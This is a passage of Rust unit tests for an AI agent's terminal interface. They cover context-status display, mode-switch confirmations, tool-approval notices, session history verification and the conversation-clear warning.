        assert_eq!(view.transcript.entries().len(), 2);
        let line = view
            .transcript
            .entries()
            .last()
            .map(Entry::text)
            .unwrap_or_default();
        assert!(line.starts_with("context: managed · revision 3"), "{line}");
        assert!(line.contains("2 hidden"), "{line}");
        assert!(line.contains("4 events saved"), "{line}");
        // Another epoch: refused, and the refusal is a notice rather than silence.
        apply(
            Frame::ContextStatus {
                envelope: envelope("e2", Some(0), 99),
                payload: Box::new(status(ContextModeState::Legacy, 0, 0)),
            },
            &mut view,
        );
        let last = view
            .transcript
            .entries()
            .last()
            .map(Entry::text)
            .unwrap_or_default();
        assert!(last.contains("another stream"), "{last}");
        assert_eq!(view.stream.watermark(), 7, "a refused frame moves nothing");
    }

    /// A step whose status did not change draws no second line, a step whose status changed
    /// does, and a status the reader asked for is drawn even when it repeats the last one.
    #[test]
    fn a_step_status_is_drawn_when_it_changes_and_an_asked_one_always() {
        let mut view = attached_view("e1", 0);
        let step = |frame_id: u64, revision: u64| Frame::ContextStatus {
            envelope: envelope("e1", Some(0), frame_id),
            payload: Box::new(status(ContextModeState::Managed, revision, 1)),
        };
        apply(step(1, 2), &mut view);
        apply(step(2, 2), &mut view);
        assert_eq!(
            view.transcript.entries().len(),
            1,
            "an unchanged status is one line"
        );
        apply(step(3, 3), &mut view);
        assert_eq!(
            view.transcript.entries().len(),
            2,
            "a new revision is a new line"
        );
        view.context_asked = true;
        apply(step(4, 3), &mut view);
        assert_eq!(
            view.transcript.entries().len(),
            3,
            "an asked status is always drawn"
        );
        assert!(!view.context_asked, "and the question is answered");
    }

    /// C14: the line ends with the last request's cache share, drawn as reported, and leaves it
    /// out when no usage has been reported.
    #[test]
    fn the_status_line_shows_the_cache_share_of_the_last_request() {
        let with = |prompt: Option<u64>, hit: Option<u64>| {
            context_status_line(&ContextStatusInfo {
                last_prompt_tokens: prompt,
                last_cache_hit_tokens: hit,
                ..status(ContextModeState::Managed, 1, 0)
            })
        };
        assert!(with(Some(400), Some(300)).ends_with(" · cache 75%"));
        assert!(with(Some(400), Some(0)).ends_with(" · cache 0%"));
        assert!(with(Some(3), Some(2)).ends_with(" · cache 66%"), "a floor");
        assert!(!with(None, None).contains("cache"));
        assert!(
            !with(Some(0), Some(0)).contains("cache"),
            "no prompt, no share"
        );
        assert!(
            with(Some(100), Some(250)).ends_with(" · cache 100%"),
            "never above"
        );
        let legacy = context_status_line(&ContextStatusInfo {
            last_prompt_tokens: Some(1_000),
            last_cache_hit_tokens: Some(900),
            ..status(ContextModeState::Legacy, 0, 0)
        });
        assert!(legacy.ends_with(" · cache 90%"), "{legacy}");
    }

    /// C14: two step statuses that differ only in the cache share draw one line: like the
    /// estimates, it moves with every step.
    #[test]
    fn a_step_status_differing_only_in_cache_share_is_one_line() {
        let mut view = attached_view("e1", 0);
        let step = |frame_id: u64, hit: u64| Frame::ContextStatus {
            envelope: envelope("e1", Some(0), frame_id),
            payload: Box::new(ContextStatusInfo {
                last_prompt_tokens: Some(400),
                last_cache_hit_tokens: Some(hit),
                ..status(ContextModeState::Managed, 2, 1)
            }),
        };
        apply(step(1, 0), &mut view);
        apply(step(2, 300), &mut view);
        assert_eq!(view.transcript.entries().len(), 1);
    }

    /// A checkpoint draws nothing for a viewer who already shows what it covers; it moves the
    /// watermark and what the store holds. The reader who asked for a reset is told it is saved.
    #[test]
    fn a_checkpoint_moves_the_watermark_and_answers_a_reset() {
        let mut view = attached_view("e1", 2);
        let checkpoint = |frame_id: u64, turn: Option<u64>, events: u64| Frame::Checkpoint {
            envelope: envelope("e1", turn, frame_id),
            payload: CheckpointInfo {
                frontier: mark("e1", frame_id, events).frontier,
                body_digest: "cd".repeat(32),
                durability: nanus_link::protocol::DurabilityState::ProcessCrash,
            },
        };
        apply(checkpoint(3, Some(0), 9), &mut view);
        assert!(
            view.transcript.entries().is_empty(),
            "a checkpoint mid-turn draws nothing"
        );
        assert_eq!(view.stream.durable_events(), 9);
        assert_eq!(view.stream.watermark(), 3);

        view.context_reset_asked = true;
        apply(checkpoint(4, None, 10), &mut view);
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said, vec!["context reset: legacy replay selected"]);
        assert!(!view.context_reset_asked);

        // A refused reset leaves nothing waiting for a checkpoint that will never come.
        view.context_reset_asked = true;
        apply(
            Frame::Refused {
                message: "a turn is running".to_owned(),
                code: None,
            },
            &mut view,
        );
        assert!(!view.context_reset_asked);
    }

    /// A refused decision is drawn in the replay's words, once: the replay already drew it, or
    /// a backlog and a live frame both carried it, and it is still one line.
    #[test]
    fn a_context_decision_is_drawn_in_the_replays_words_once() {
        let mut view = attached_view("e1", 0);
        let decision = |frame_id: u64| Frame::ContextDecision {
            envelope: envelope("e1", Some(0), frame_id),
            payload: ContextDecisionInfo {
                decision_id: "d1".to_owned(),
                outcome: DecisionState::Rejected,
                revision: None,
                error_code: Some("stale_base".to_owned()),
            },
        };
        apply(decision(1), &mut view);
        apply(decision(2), &mut view);
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said, vec!["context proposal rejected: stale_base"]);

        // One the replayed log already drew is not drawn from the frame.
        let mut replayed = attached_view("e1", 0);
        replayed
            .decisions_shown
            .insert(decision_key("d1", DecisionState::Rejected));
        apply(decision(1), &mut replayed);
        assert!(replayed.transcript.entries().is_empty());

        // And an accepted one draws nothing: its revision is what describes it.
        let mut accepted = attached_view("e1", 0);
        apply(
            Frame::ContextDecision {
                envelope: envelope("e1", Some(0), 1),
                payload: ContextDecisionInfo {
                    decision_id: "d2".to_owned(),
                    outcome: DecisionState::Accepted,
                    revision: Some(3),
                    error_code: None,
                },
            },
            &mut accepted,
        );
        assert!(accepted.transcript.entries().is_empty());
    }

    /// `/context` reads and `/context reset` resets; a word it does not take is refused rather
    /// than guessed at, a reset during a turn is refused where the reader is looking, and a
    /// recording has nothing to ask.
    #[test]
    fn the_context_command_reaches_the_agent_as_the_request_it_names() {
        assert_eq!(context_action("/context"), Ok(ContextAction::Status));
        assert_eq!(context_action("/context status"), Ok(ContextAction::Status));
        assert_eq!(context_action("/context reset"), Ok(ContextAction::Reset));
        assert!(context_action("/context wipe").is_err());
        assert!(matches!(
            route_submission(String::from("/context reset"), true),
            Routed::ContextChooser(Some(crate::context::ContextChoice::Reset))
        ));

        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        request_context(ContextAction::Status, &mut source, &mut view);
        request_context(ContextAction::Reset, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            [
                Request::Context {
                    action: ContextAction::Status
                },
                Request::Context {
                    action: ContextAction::Reset
                }
            ]
        );
        assert!(view.context_asked && view.context_reset_asked);

        let mut busy = Scripted::new(Vec::new());
        let mut turning = ViewState::new();
        turning.busy = true;
        request_context(ContextAction::Reset, &mut busy, &mut turning);
        request_context(ContextAction::Status, &mut busy, &mut turning);
        assert_eq!(
            busy.requests.borrow().as_slice(),
            [Request::Context {
                action: ContextAction::Status
            }],
            "a read is sent during a turn and a reset is not"
        );
        assert!(!turning.context_reset_asked);

        let mut recording = Scripted::recording(Vec::new());
        let mut reading = ViewState::new();
        request_context(ContextAction::Status, &mut recording, &mut reading);
        assert!(recording.requests.borrow().is_empty());
        assert_eq!(reading.transcript.entries().len(), 1);
    }

    /// Named changes and the chooser both require reviewing impact and an explicit yes; stray
    /// keys and repeated Enter cannot switch modes or leak into the draft behind the dialog.
    #[test]
    fn context_switching_requires_confirmation_and_escape_changes_nothing() {
        use crate::context::ContextChoice;
        assert_eq!(
            route_submission("/context".into(), true),
            Routed::ContextChooser(None)
        );
        for (word, choice, action) in [
            ("legacy", ContextChoice::Legacy, ContextAction::Legacy),
            ("managed", ContextChoice::Managed, ContextAction::Managed),
            ("reset", ContextChoice::Reset, ContextAction::Reset),
        ] {
            assert_eq!(
                route_submission(format!("/context {word}"), true),
                Routed::ContextChooser(Some(choice))
            );
            let mut source = Scripted::new(Vec::new());
            let mut view = attached_view("e1", 0);
            view.input.insert('x');
            open_context_chooser(Some(choice), &mut source, &mut view);
            assert_eq!(source.requests.borrow().len(), 1, "only a status read");
            assert!(
                matches!(
                    handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
                    Outcome::Continue
                ),
                "wait for the current status before confirmation"
            );
            apply(
                Frame::ContextStatus {
                    envelope: envelope("e1", None, 1),
                    payload: Box::new(status(ContextModeState::Legacy, 0, 0)),
                },
                &mut view,
            );
            for code in [KeyCode::Enter, KeyCode::Char('z'), KeyCode::Enter] {
                assert!(matches!(
                    handle_key(key(code, KeyModifiers::NONE), &mut view),
                    Outcome::Continue
                ));
            }
            // The keyboard is modal, but copy/quit retain their global meanings.
            assert_context_modal_keys(&mut view);
            assert_eq!(view.input.text(), "x");
            assert!(view.context_dialog.is_some());
            let Outcome::SetContext(sent) =
                handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view)
            else {
                panic!("explicit yes must confirm")
            };
            assert_eq!(sent, action);
            request_context(sent, &mut source, &mut view);
            assert_eq!(view.context_change_asked, Some(choice));
            assert_eq!(
                view.context_mode,
                nanus_domain::context::managed::ContextMode::Legacy,
                "the view never switches optimistically"
            );
            assert_eq!(
                source.requests.borrow().last(),
                Some(&Request::Context { action })
            );
            assert!(view.context_dialog.is_none());
        }
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        open_context_chooser(None, &mut source, &mut view);
        handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert_eq!(
            view.context_dialog.as_ref().unwrap().confirming,
            Some(ContextChoice::Managed)
        );
        handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(view.context_dialog.is_none());
        assert_eq!(
            source.requests.borrow().as_slice(),
            [Request::Context {
                action: ContextAction::Status
            }]
        );
    }

    fn assert_context_modal_keys(view: &mut ViewState) {
        for modifiers in [KeyModifiers::CONTROL, KeyModifiers::ALT] {
            assert!(
                matches!(
                    handle_key(key(KeyCode::Char('y'), modifiers), view),
                    Outcome::Continue
                ),
                "a modified y is not confirmation"
            );
        }
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), view),
            Outcome::Copy
        ));
        assert!(matches!(
            handle_key(key(KeyCode::Char('q'), KeyModifiers::CONTROL), view),
            Outcome::Quit
        ));
    }

    /// Changes are unavailable while busy or viewing a recording. A queue cannot race a confirmed
    /// change: it waits for the saved status or refusal, not just the checkpoint announcement.
    #[test]
    fn context_changes_are_idle_only_and_queue_waits_for_acknowledgement() {
        use crate::context::ContextChoice;
        for recording in [false, true] {
            let mut source = if recording {
                Scripted::recording(Vec::new())
            } else {
                Scripted::new(Vec::new())
            };
            let mut view = ViewState::new();
            view.busy = !recording;
            open_context_chooser(None, &mut source, &mut view);
            assert!(source.requests.borrow().is_empty());
            assert!(view.context_dialog.is_none());
        }
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        open_context_chooser(None, &mut source, &mut view);
        view.enqueue("next".into());
        flush_queue(&mut source, &mut view);
        assert!(view.has_queued(), "a chooser pauses the queue");
        view.context_dialog = None;
        view.context_asked = false;
        request_context(ContextAction::Managed, &mut source, &mut view);
        flush_queue(&mut source, &mut view);
        assert!(view.has_queued());
        apply(
            Frame::Checkpoint {
                envelope: envelope("e1", None, 1),
                payload: CheckpointInfo {
                    frontier: mark("e1", 1, 1).frontier,
                    body_digest: "ab".repeat(32),
                    durability: nanus_link::protocol::DurabilityState::ProcessCrash,
                },
            },
            &mut view,
        );
        assert_eq!(view.context_change_asked, Some(ContextChoice::Managed));
        apply(
            Frame::ContextStatus {
                envelope: envelope("e1", None, 2),
                payload: Box::new(status(ContextModeState::Managed, 0, 0)),
            },
            &mut view,
        );
        assert!(view.context_change_asked.is_none());
        assert_eq!(
            view.context_mode,
            nanus_domain::context::managed::ContextMode::Managed
        );
        flush_queue(&mut source, &mut view);
        assert!(!view.has_queued());
        assert!(
            view.busy,
            "the next prompt was sent after the status acknowledged the mode"
        );
        view.busy = false;
        request_context(ContextAction::Legacy, &mut source, &mut view);
        apply(
            Frame::Refused {
                message: "could not checkpoint".into(),
                code: None,
            },
            &mut view,
        );
        assert!(view.context_change_asked.is_none());
        assert_eq!(
            view.context_mode,
            nanus_domain::context::managed::ContextMode::Managed
        );
    }

    /// A trimmed prompt is drawn where the gap is, because an answer that contradicts
    /// something dropped is not the model being wrong.
    #[test]
    fn an_elision_frame_is_drawn_as_a_notice() {
        let mut view = ViewState::new();
        apply(
            Frame::Elided {
                dropped_messages: 12,
                dropped_turns: 2,
            },
            &mut view,
        );
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said.len(), 1, "{said:?}");
        let notice = said.first().copied().unwrap_or_default();
        assert!(notice.contains("12"), "{notice}");
        assert!(notice.contains("2 turns"), "{notice}");
        // It is a notice rather than prose: nothing here is the model's words.
        assert_eq!(
            view.transcript.entries().first().map(Entry::kind),
            Some(&EntryKind::Notice)
        );
    }

    /// The agent's own state is what the interface draws, so a state chosen elsewhere — a
    /// second view, or a startup flag the agent applied — reaches this one.
    #[test]
    fn an_approval_change_frame_sets_the_drawn_state() {
        let mut view = ViewState::new();
        apply(
            Frame::ApprovalChanged {
                state: ApprovalState::AllCalls,
            },
            &mut view,
        );
        assert_eq!(view.approval, ApprovalPolicy::AllCalls);

        apply(
            Frame::ApprovalChanged {
                state: ApprovalState::PerCall,
            },
            &mut view,
        );
        assert_eq!(view.approval, ApprovalPolicy::PerCall);
    }

    /// A standing approval for every session is drawn as a notice when it comes into force, so a
    /// reader is told rather than left to infer it from a question that never comes.
    #[test]
    fn an_approved_tools_frame_is_drawn_once_when_the_set_changes() {
        let mut view = ViewState::new();
        let set = || Frame::ApprovedToolsChanged {
            tools: vec!["bash".to_owned()],
        };
        apply(set(), &mut view);
        assert_eq!(view.approved_tools, ["bash"]);
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert!(
            matches!(said.as_slice(), [notice] if notice.contains("bash")),
            "{said:?}"
        );
        assert_eq!(
            view.transcript.entries().first().map(Entry::kind),
            Some(&EntryKind::Notice)
        );

        // The other direction: the same set again — a second attachment repeats it — draws
        // nothing new.
        apply(set(), &mut view);
        assert_eq!(view.transcript.entries().len(), 1);
    }

    /// A conversation the interface moves to starts with an empty transcript, so the standing
    /// approvals the agent repeats on that attachment are drawn there again rather than taken as
    /// already said by a notice that was cleared away with the old conversation.
    #[test]
    fn the_standing_approvals_are_drawn_again_in_the_conversation_moved_to() {
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("s-old"));
        let set = || Frame::ApprovedToolsChanged {
            tools: vec!["bash".to_owned()],
        };
        apply(set(), &mut view);
        let mut source = Scripted::new(Vec::new());
        begin_new_conversation(
            crate::maintenance::Switch::Clear {
                old_id: String::from("s-old"),
                name: None,
            },
            &mut source,
            &mut view,
        );
        apply(
            Frame::Attached {
                session: session_info("s-new"),
                stream: mark("p2-h1", 0, 0),
            },
            &mut view,
        );
        assert!(
            !shown(&view).iter().any(|text| text.contains("bash")),
            "the old notice went with the old transcript"
        );
        apply(set(), &mut view);
        let approved = |view: &ViewState| {
            shown(view)
                .iter()
                .filter(|text| text.contains("approved for every session"))
                .count()
        };
        assert_eq!(approved(&view), 1, "{:?}", shown(&view));
        assert_eq!(view.approved_tools, ["bash"]);

        // The other direction: within the conversation moved to, a repeat is still not news.
        apply(set(), &mut view);
        assert_eq!(approved(&view), 1, "{:?}", shown(&view));
    }

    /// A turn that ends takes any open question with it, so the reader is not asked to decide
    /// something that is already over.
    #[test]
    fn an_ending_frame_closes_an_open_question() {
        let mut view = ViewState::new();
        apply(
            Frame::Approval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: None,
            },
            &mut view,
        );
        assert!(view.pending_approval.is_some(), "the question is open");
        apply(
            Frame::Done {
                answer: "I could not run it".to_owned(),
                reason: TurnEnd::Completed,
            },
            &mut view,
        );
        assert!(
            view.pending_approval.is_none(),
            "the ending closes the question"
        );

        apply(
            Frame::Approval {
                call_id: "a2".to_owned(),
                tool: "bash".to_owned(),
                reason: None,
            },
            &mut view,
        );
        apply(
            Frame::Failed {
                message: "the link went away".to_owned(),
            },
            &mut view,
        );
        assert!(
            view.pending_approval.is_none(),
            "and a failure does too: there is nothing left to answer"
        );
    }

    #[test]
    fn attaching_a_scripted_source_queues_its_frames() {
        // The property the event loop depends on: `attach` is what puts frames on the
        // channel, and it runs before the first draw.
        let (frames, mut receiver) = mpsc::channel::<Frame>(8);
        let mut source = Scripted::new(vec![Frame::Done {
            answer: "answered".to_owned(),
            reason: TurnEnd::Completed,
        }]);
        source.attach(&frames);
        assert_eq!(
            receiver.try_recv().ok(),
            Some(Frame::Done {
                answer: "answered".to_owned(),
                reason: TurnEnd::Completed,
            })
        );
    }

    #[test]
    fn a_recording_does_not_accept_prompts() {
        // The negative half of the submission guard, and the reason the interface can
        // tell a reader from a driver without asking the agent.
        let recording = Recording::new(session());
        assert!(!recording.accepts_prompts());
        assert_eq!(recording.initial_scroll(), 0);
        assert_eq!(
            Recording::new(session()).scrolled_back(50).initial_scroll(),
            50
        );
    }

    #[test]
    fn the_interface_refuses_a_terminal_that_is_not_there() {
        // `ratatui::init` panics rather than returning when there is no terminal, so a
        // piped invocation used to abort with a message about the drawing library. The
        // refusal is what turns that into an error a person can read.
        let refused = require_terminal(false);
        assert!(refused.is_err(), "a missing terminal must be refused");
        let Err(error) = refused else {
            return;
        };
        assert!(error.to_string().contains("terminal"), "{error}");
        assert!(require_terminal(true).is_ok(), "a terminal is accepted");
    }

    #[test]
    fn a_history_read_distinguishes_nothing_stored_from_something_unreadable() {
        // Two ways reading a conversation's history can go wrong, and they are different
        // things:
        //
        //   - nothing is stored: a new session, which is not a failure at all;
        //   - something is stored and cannot be read: a damaged log.
        //
        // Both fall back to an empty conversation, and that is the *policy* this pins — a
        // damaged transcript must not become a refusal to start. The difference is the notice:
        // a new session has nothing to say, and a damaged one says it could not be read rather
        // than showing an empty transcript as though the session had none. Either way the
        // session's identity survives, so a reader is still in the right conversation.
        let home = std::env::temp_dir().join(format!("nanus-tui-history-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&home);
        let store = block_on(JsonlStore::new(&home)).expect("a store in the temporary directory");

        let recorded = SessionId::new("recorded");
        let mut saved = Session::new(recorded, 1, "/work");
        saved.append(nanus_domain::SessionEvent::UserMessage {
            content_blocks: None,
            text: "hello".to_owned(),
        });
        block_on(store.save(&saved)).expect("save");

        // The damaged log is written before the store is shared, because `handle` consumes
        // it and `session_dir` is the concrete type's own answer to where a log lives.
        let damaged = SessionId::new("damaged");
        let dir = JsonlStore::session_dir(&store, &damaged).expect("a session directory");
        std::fs::create_dir_all(&dir).expect("the directory");
        std::fs::write(dir.join("session.jsonl"), "not a session at all\n").expect("a damaged log");
        let store = store.handle();

        let info = |session: &str| SessionInfo {
            session: session.to_owned(),
            name: None,
            title: None,
            events: 0,
            busy: false,
            viewers: 1,
        };
        let whole = frontier_of(&saved, 1);
        let nothing = mark("e1", 0, 0).frontier;

        let (read, notice) = block_on(history(&store, &info("recorded"), &whole, "/work"));
        assert_eq!(read.event_count(), 1, "a recorded log comes back whole");
        assert_eq!(notice, None);

        let (fresh, notice) = block_on(history(&store, &info("never-saved"), &nothing, "/work"));
        assert_eq!(fresh.event_count(), 0, "nothing stored is an empty session");
        assert_eq!(fresh.id().as_str(), "never-saved");
        assert_eq!(fresh.cwd(), "/work");
        assert_eq!(notice, None, "and nothing to say about it");

        let (broken, notice) = block_on(history(&store, &info("damaged"), &nothing, "/work"));
        assert_eq!(broken.event_count(), 0, "a damaged log reads as empty");
        assert_eq!(
            broken.id().as_str(),
            "damaged",
            "and it is still the session the client attached to"
        );
        assert!(
            notice.is_some_and(|notice| notice.contains("could not be read")),
            "but the reader is told, rather than shown an empty conversation as though it were one"
        );
    }

    /// The frontier of `session` at `count` events, as an attachment advertises it.
    fn frontier_of(session: &Session, count: u64) -> FrontierInfo {
        FrontierInfo {
            session_id: session.id().as_str().to_owned(),
            event_count: count,
            prefix_blake3: session
                .prefix_digest(count)
                .map(|digest| digest.as_str().to_owned())
                .unwrap_or_default(),
            projection_revision: 0,
        }
    }

    /// T13, the client's half: a file that grew after the attachment is clipped to the
    /// advertised prefix and verified, and one that is shorter or not the advertised prefix is
    /// refused with a notice rather than drawn.
    #[test]
    fn a_stored_session_is_read_only_through_the_advertised_frontier() {
        let id = SessionId::new("s");
        let mut stored = Session::new(id.clone(), 1, "/work");
        for text in ["first", "second", "third", "fourth"] {
            stored.append(nanus_domain::SessionEvent::UserMessage {
                text: text.to_owned(),
                content_blocks: None,
            });
        }
        let at_two = frontier_of(&stored, 2);

        // Grown since: the two events past the frontier are the backlog's, not the disk's.
        let (clipped, notice) = read_through(Ok(stored.clone()), &id, &at_two, "/work");
        assert_eq!(notice, None);
        assert_eq!(clipped.event_count(), 2);
        assert_eq!(clipped.log().events(), &stored.log().events()[..2]);

        // Shorter than the frontier: refused, not padded and not shown.
        let shorter = stored.prefix(1).expect("a prefix");
        let (shown, notice) = read_through(Ok(shorter), &id, &at_two, "/work");
        assert_eq!(shown.event_count(), 0);
        assert!(notice.is_some_and(|notice| notice.contains("fewer")));

        // The same length, a different history: refused.
        let mut other = Session::new(id.clone(), 1, "/work");
        for text in ["someone", "else"] {
            other.append(nanus_domain::SessionEvent::UserMessage {
                text: text.to_owned(),
                content_blocks: None,
            });
        }
        let (shown, notice) = read_through(Ok(other), &id, &at_two, "/work");
        assert_eq!(shown.event_count(), 0);
        assert!(notice.is_some_and(|notice| notice.contains("not the one")));

        // Nothing stored where the agent says something is: said, not silently empty.
        let missing = Err(StoreError::NotFound { id: "s".to_owned() });
        let (shown, notice) = read_through(missing, &id, &at_two, "/work");
        assert_eq!(shown.event_count(), 0);
        assert!(notice.is_some());
    }

    /// The notice a refused read leaves is the first thing the transcript shows, so an empty
    /// conversation is never mistaken for one with no history.
    #[test]
    fn a_refused_read_opens_the_transcript_with_its_reason() {
        struct Refused(Session);
        impl SessionSource for Refused {
            fn session(&self) -> &Session {
                &self.0
            }
            fn accepts_prompts(&self) -> bool {
                true
            }
            fn opening_notice(&self) -> Option<String> {
                Some(String::from("the stored session could not be read"))
            }
            fn stream(&self) -> Option<StreamCursor> {
                Some(StreamCursor::attached("e1", 7, 3))
            }
        }
        let view =
            opening_view(&Refused(Session::new(SessionId::new("s"), 0, "/w"))).expect("a view");
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said, vec!["the stored session could not be read"]);
        assert_eq!(
            view.stream.watermark(),
            7,
            "the attachment's position is kept"
        );
        assert_eq!(view.stream.epoch(), Some("e1"));
    }

    #[test]
    fn a_reload_takes_the_sessions_latest_form_and_leaves_a_missing_one_alone() {
        // The summary printed on the way out is a claim about the session, and the copy a live
        // client holds was taken when it attached. Re-reading is what makes the claim true for
        // the turns this interface watched; a session the store has never been given is not a
        // failure but an absence, and the caller keeps what it had.
        let home = std::env::temp_dir().join(format!("nanus-tui-reload-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&home);
        let store = block_on(JsonlStore::new(&home)).expect("a store in the temporary directory");

        let id = SessionId::new("live");
        let mut saved = Session::new(id.clone(), 1_700_000_000_000, "/work");
        saved.append(nanus_domain::SessionEvent::UserMessage {
            content_blocks: None,
            text: "read the file".to_owned(),
        });
        block_on(store.save(&saved)).expect("save");
        let store = store.handle();

        let reread = reloaded(&store, &id).expect("a stored session comes back");
        assert_eq!(
            reread.event_count(),
            1,
            "the store's form is what is returned"
        );
        assert_eq!(reread.cwd(), "/work");

        assert!(
            reloaded(&store, &SessionId::new("never-saved")).is_none(),
            "nothing stored is an absence, not an empty session"
        );
    }

    #[test]
    fn connecting_to_a_socket_nobody_is_serving_is_an_error_rather_than_a_panic() {
        let missing = Path::new("/definitely/not/a/socket");
        let store = nanus_kernel::runtime::block_on(open_store_for_test());
        let outcome = block_on(Remote::connect(
            missing,
            &store,
            Target::New { name: None },
            None,
        ));
        assert!(outcome.is_err(), "a missing socket is refused");
        let Err(error) = outcome else { return };
        assert!(error.contains("/definitely/not/a/socket"), "{error}");
    }

    fn session_info(id: &str) -> SessionInfo {
        SessionInfo {
            session: id.to_owned(),
            name: None,
            title: None,
            events: 0,
            busy: false,
            viewers: 1,
        }
    }

    /// The text of every entry a view holds, in order, for asserting what a reader is shown.
    fn shown(view: &ViewState) -> Vec<String> {
        view.transcript
            .entries()
            .iter()
            .map(|entry| entry.text().to_owned())
            .collect()
    }

    /// A `/clear` on a live conversation opens its warning; `Esc` keeps the conversation and only
    /// `y` stops it, and nothing is sent until then.
    #[test]
    fn clear_on_a_live_conversation_asks_first_and_escape_keeps_it() {
        assert_eq!(
            route_submission(String::from("/clear"), true),
            Routed::ClearSession
        );
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("s-old"));
        open_clear_dialog(&source, &mut view);
        let dialog = view.clear_dialog.clone().expect("the warning is open");
        assert_eq!(
            dialog.old_id, "s-old",
            "it names the conversation it would stop"
        );
        assert!(!dialog.busy);
        assert!(source.requests.borrow().is_empty(), "opening sends nothing");

        // Other keys are not answers.
        assert!(matches!(
            handle_key(key(KeyCode::Char('x'), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(view.clear_dialog.is_some(), "a stray key keeps the warning");

        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(view.clear_dialog.is_none(), "escape keeps the conversation");
        assert!(source.requests.borrow().is_empty(), "and sends nothing");
        let _ = &mut source;
    }

    /// A `y` that reaches a preview or the clear warning before the keyboard has been quiet is
    /// held, not taken; `Esc` is taken at once; and after a pause the same `y` answers.
    #[test]
    fn a_confirmation_takes_only_escape_until_the_keyboard_has_been_quiet() {
        let source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("s-old"));
        apply(
            Frame::HandoffDraft {
                draft_id: String::from("d1"),
                text: String::from("source_session: s\n\nthe narrative"),
            },
            &mut view,
        );
        let typed = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        assert!(matches!(typed, Outcome::Continue), "a typed y is held");
        assert!(view.preview.is_some(), "the preview is still open");
        assert!(
            view.status.contains(crate::view::HELD_KEY_NOTICE),
            "{}",
            view.status
        );
        pause(&mut view);
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::CommitHandoff { .. }
        ));

        open_clear_dialog(&source, &mut view);
        let early = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        assert!(matches!(early, Outcome::Continue));
        assert!(view.clear_dialog.is_some(), "the warning stays open");
        handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(view.clear_dialog.is_none(), "escape is never held");

        apply(
            Frame::CompactDraft {
                draft_id: String::from("d2"),
                text: String::from("the summary"),
                dropped_turns: 0,
                usage: None,
                boundary_event_count: 8,
            },
            &mut view,
        );
        pause(&mut view);
        handle_key(key(KeyCode::Char('x'), KeyModifiers::NONE), &mut view);
        let after_stray = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        assert!(
            matches!(after_stray, Outcome::Continue),
            "a stray key starts the quiet again"
        );
        pause(&mut view);
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::CommitCompact(_)
        ));
    }

    /// A clear that waited on a turn drops the prompts queued behind it, says so, and sends only
    /// `New`: nothing typed for the old conversation reaches the new one.
    #[test]
    fn a_clear_that_waited_on_a_turn_never_sends_its_queued_prompts_into_the_new_session() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.busy = true;
        view.enqueue(String::from("and then refactor X"));
        view.enqueue(String::from("and test it"));
        ask_clear(String::from("s-old"), None, &mut source, &mut view);
        apply(
            Frame::Done {
                answer: String::new(),
                reason: TurnEnd::Interrupted,
            },
            &mut view,
        );
        flush_queue(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::Interrupt, Request::New { name: None }],
            "the turn is stopped, a new conversation is asked for, and no prompt is sent"
        );
        assert!(!view.has_queued(), "the queued prompts are dropped");
        assert!(
            shown(&view)
                .iter()
                .any(|text| text.contains("2 queued prompts")),
            "the reader is told what was dropped"
        );
    }

    /// Without a clear, a turn's ending still sends the next queued prompt.
    #[test]
    fn a_turns_ending_without_a_clear_still_sends_the_next_queued_prompt() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.busy = true;
        view.enqueue(String::from("and then refactor X"));
        apply(
            Frame::Done {
                answer: String::new(),
                reason: TurnEnd::Completed,
            },
            &mut view,
        );
        flush_queue(&mut source, &mut view);
        assert!(
            source
                .requests
                .borrow()
                .iter()
                .any(|request| matches!(request, Request::Prompt { .. })),
            "{:?}",
            source.requests.borrow()
        );
    }

    /// `y` on the warning is the one answer that asks for the clear.
    #[test]
    fn y_on_the_clear_warning_confirms_the_clear_of_that_conversation() {
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("s-old"));
        let mut source = Scripted::new(Vec::new());
        open_clear_dialog(&source, &mut view);
        pause(&mut view);
        let outcome = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        let Outcome::ClearSession { old_id, name } = outcome else {
            panic!("y confirms the clear")
        };
        assert_eq!(old_id, "s-old");
        assert_eq!(name, None);
